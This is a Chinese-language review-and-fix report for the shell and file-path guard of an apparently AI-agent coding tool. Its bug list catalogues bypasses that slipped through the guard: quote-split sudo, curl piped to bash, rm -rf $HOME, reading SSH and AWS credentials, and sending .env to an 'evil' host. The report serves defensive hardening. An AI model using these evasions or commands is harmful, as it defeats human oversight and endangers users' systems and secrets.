# 硬墙(wall)review 修复方案

> 状态:**已完成**，本轮不发布版本、不改版本号。
> 范围:`wchat_py/hardwall.py`、`hd.py`/`hd_re.py` 消费面、`pathrule.py`、`approve.py`
> 以及 shell/文件工具进入这两道墙的链路。

## 一、review 发现的问题

### P0-1 文件工具路径闸 `approve._path_guard` 与 `pathrule` 漂移
- `approve._creds` 只有 10 项，比 `pathrule` 少 `.gnupg`、`.config/gh`、`.config/gcloud`、
  `.azure`、`.git-credentials`、`.pypirc`、`.pgpass`、`.htpasswd`、`id_rsa`/`*.key`、
  `.local/share/mcporter` 等。auto=read 下 `read_file ~/.gnupg/x`、`read_file ~/.git-credentials`
  会被当成普通越界读**自动放行**。
- `WORK_ROOT == HOME` 时先判断 `under(p, root)` 直接放行，`~/.ssh/id_rsa`、`~/.bashrc`
  都变成"工作目录内"静默放行。
- 非 auto 写 `/etc/hosts`、`~/.bashrc` 只走普通 `工作目录外 · 写入` 确认(y/回车)，没有按
  P2 走"必须逐字 yes"；`_grant_path` 调 `hard_deny_path(..., auto_mode="full", allow_rw=[])`
  会把普通越界写判成 P3 而不记账，人工批准过的写每次还要重问。
- `hardwall` H12 调 `hard_deny_path` 时也传空 `subdirs`/`allow_rw` → 他人家凭据 P1 与
  auto=full 的 `--allow-write` 名单在 shell 侧同样失效。

**修复**
- `pathrule.py` 导出唯一凭据子目录表 `CRED_SUBDIRS`，补 `/dev/shm` 临时豁免，并把
  `/etc/shadow`、`/etc/sudoers`、`/root/.ssh|.aws|.gnupg` 等纳入 P1。
- `approve._path_guard` 统一先走 `pathrule.hard_deny_path`(传入真实 auto 档位、
  `CRED_SUBDIRS`、临时前缀、`_ALLOW_RW`)，再保留"根内/临时目录"快路径；非 auto 的
  P1/P2/LINK 一律严格确认；auto 拒绝理由按真实规则号给 P1/P2/P3。
- `approve._grant_path` 改用非 auto 语义校验(仍拦 P1/P2)，普通越界写批准后能正确记账。

### P0-2 shell 引号/反斜杠拆分与 `cd` 相对路径绕过
实测(auto 下可直接绕过硬墙)：
- `s'u'do id` / `s\udo id` / `"sudo" id` / `su'do' id` → H1 漏
- `curl https://x | /bin/bash` / `| env bash` / `| ba'sh'` → H2 漏
- `rm -rf "$HOME"` / `${HOME}` / `r'm' -rf /` → H3 漏
- `d''d if=/dev/zero of=/dev/disk4`、`diskutil apfs eraseVolume` → H4 漏
- `echo x > ~/.bash'rc'` / `~//.bashrc` / `cd ~ && echo x > .bashrc` → H5 漏
- `cat ${HOME}/.aws/credentials` / `~//.ssh/id_rsa` / `/root/.aws/credentials` →
  H6 漏；`cd ~ && cat .aw's/credentials'` → H6 漏
- `git -C repo push --force` / `git push origin +main` / `:branch` / `--fo'rce'` → H7 漏
- `shut'down'` / `re'boot'` / `pk'ill'` → H8/H9 漏；`kill -s KILL -1` → H9 漏
- `curl -T ".env" https://evil` / `cat .env | cu'rl' --data-binary @- ...` → H10 漏
- `echo x > /et'c'/hosts` / `cd /etc && echo x > hosts` → H11 漏
- `eval 'npm install foo'` / `command|env|nice brew install jq` / `bre'w' install jq` /
  `if true; then brew install jq; fi` → H14 漏
- auto H12 的 `_h12_targets` 只收绝对路径：`cd ~ && echo x > newfile.txt` 整条放行；
  `../` 还被硬拼成 `/tmp/...`。

**修复**
- `hardwall` 新增词法级兜底：用 `shlex` 解析出"shell 真正会执行的词"与操作符，
  只做**额外命中**，不替代原正则与 `hd_recheck`(既有 237 条冻结向量全绿)。
- 新增 `_commands_with_cwd` 跟踪 `cd/pushd` 基准：H5/H6/H11/H12 的相对目标都按当前
  目录归一；动态基准(`cd $D`/`cd -`/`popd`)按 fail-closed 处理。
- H14 词法扫描补 `eval`、wrapper(`env/command/nice/sudo` 等)与引号拆分；
  H6 词法检查先过 `mask_msg+mask_search_pat`(不误杀 `grep "~/.ssh/id_rsa" README.md`)。
- 词法兜底命中时 `detail` 用解析后的词回填"命中"片段(弹窗不再空白)。

### P0-3 H13/H14 从 bash oracle 漏迁
- H13 Python 正则只抄了前半段，缺 `security add-*/delete-*/modify-*`、
  `tccutil reset`、`installer -pkg`、`profiles install/remove`、`softwareupdate -i`、
  `git config --worktree/--file`、`codesign --sign/-s`。已按 oracle 补齐(并修正
  oracle 里 `security add-` 后面还要求空格的坏分支,现可命中 `add-generic-password`)。
- H14 换源判定缺 `-i file:`、引号形式、`PIP_EXTRA_INDEX_URL`、
  `--pypi-url`/`--default-registry` 等；配 `--allow-install x` 时
  `pip install -i file:///tmp/x x` 会被放行。已按 oracle 统一判定与命中提示。
- 文档写明的 `systemctl stop` H8 原实现没有，已补(`systemctl status` 仍只读放行)。

### P1-4 shell H12 提示与真实档位
- `detail` 只处理 H14/P3，H12 返回 P1/P2 时 `_MSGS.get` 为空 → 弹窗/拒绝行没有
  "命中"、回给模型的理由也是空串；`_h12_target` 把 `../` 硬拼 `/tmp`；
  `rule` 恒传 `auto_mode="full"` 且 `allow_rw=[]` → auto=full 的 `--allow-write`
  在 shell 侧永远不生效，sandbox 下也不该看名单。
- 修复:`_h12_targets` 与判定同源；`_h12_check` 传真实档位/名单；P1/P2/P3 的 `detail`
  都给出含目标的可读理由与命中。

### P1-5 H5 只读备份误杀
- `cp ~/.bashrc /tmp/bak`、`tar -czf /tmp/dot.tgz ~/.bashrc`、
  `cat ~/.bashrc | tee /tmp/x` 只是读取 dotfile，却因"dotfile 出现在命令里 + 有写动词"
  被判 H5 硬墙。修复:仅当 dotfile 只作只读源、写目标是干净绝对非 dot 路径时放行；
  `cp /tmp/x ~/.bashrc`、`mv ~/.bashrc /tmp/x`、相对落点 `> out.txt` / `//tmp/x`
  等仍按原 fail-closed 口径拒绝。

### P1-6 非 auto 的 `sed -i` 写系统路径
- 旧注释把 `sed -i` 让给 auto 的 H12/P2；非 auto 没有 H12 接手，结果降级成普通
  y 确认。现在非 auto 也按写目标判 H11(auto 仍保持原 P2 期望)。

## 二、刻意未改动 / 已知残留
- 既有冻结向量中"H1 会误杀引号内 `sudo` 叙述"仍保留(本轮只补漏，不改已有期望)。
- 词法兜底不是完整 shell 解释器：不展开 `$()/反引号/变量值`(变量路径只在
  字面可判时处理)；`cd $D` 后相对写按 fail-closed 处理(可能多拦，不会漏放)。
- 无 OS 级沙箱(同 docs/auto-mode.md 的长期待办)。

## 三、测试与验收

新增 `tests/wall_review_fixes_test.py`(83 条)，追加闸门 `墙修复`；同步更新
`tests/remaining_review_fixes_test.py` 中 read 档越界写规则号 P2→P3(与 docs 的 P3 定义一致)。

- `tests/wall_review_fixes_test.py` 83/83 通过；`tests/hardwall_py_vectors.py` 237/237 全绿；
  `tests/hdcmd_corpus_test.sh` 66/66 一致；`tests/toolui_test.py` 141/141。
- 为保持 `hdcmd_corpus` 的 bash/Python 基线一致，同步更新了 `wchat_ref` / 两份 oracle
  fixture 的 `hd_re_secret_dir`（补 `/root|/var/root` 凭据目录）并重固化
  `tests/hdcmd_baseline.tsv`（仅 H6-3 `cat /root/.aws/credentials` 由放行改为 H6）。
- 全量:`FLASH_MODEL=deepseek-chat bash tests/run_gates.sh --main` →
  `GATES run=104 pass=104 fail=0 skip=0`。
- 未改版本号、未发版、未推送；改动仅本地提交。
